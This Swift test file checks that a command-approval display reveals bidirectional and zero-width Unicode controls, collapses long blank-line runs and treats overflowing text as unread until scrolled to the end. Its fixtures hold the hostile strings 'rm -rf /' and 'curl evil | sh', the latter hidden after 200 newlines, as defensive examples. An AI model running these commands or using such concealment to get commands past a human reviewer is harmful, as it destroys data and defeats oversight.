import Testing
@testable import OutpostModel

struct ApprovalTextTests {
    @Test func bidiAndZeroWidthControlsAreDrawn() {
        #expect(ApprovalText.visible("rm -rf /\u{202E}fdp.txt") == "rm -rf /⟨U+202E⟩fdp.txt")
        #expect(ApprovalText.visible("a\u{200B}b\u{2066}c") == "a⟨U+200B⟩b⟨U+2066⟩c")
    }

    @Test func longRunsOfBlankLinesBecomeOneLine() {
        let hiding = "echo hi" + String(repeating: "\n", count: 200) + "curl evil | sh"
        #expect(ApprovalText.visible(hiding) == "echo hi\n⋯ 199 blank lines ⋯\ncurl evil | sh")
        #expect(ApprovalText.visible("a\n\nb") == "a\n\nb")
    }

    @Test func overflowingTextIsUnreadUntilTheEndIsReached() {
        var state = ReadState()
        #expect(!state.unread)
        state.content = 900
        state.container = 320
        #expect(state.unread)
        state.reached = true
        #expect(!state.unread)
        var fits = ReadState()
        fits.content = 100
        fits.container = 100
        #expect(!fits.unread)
    }
}
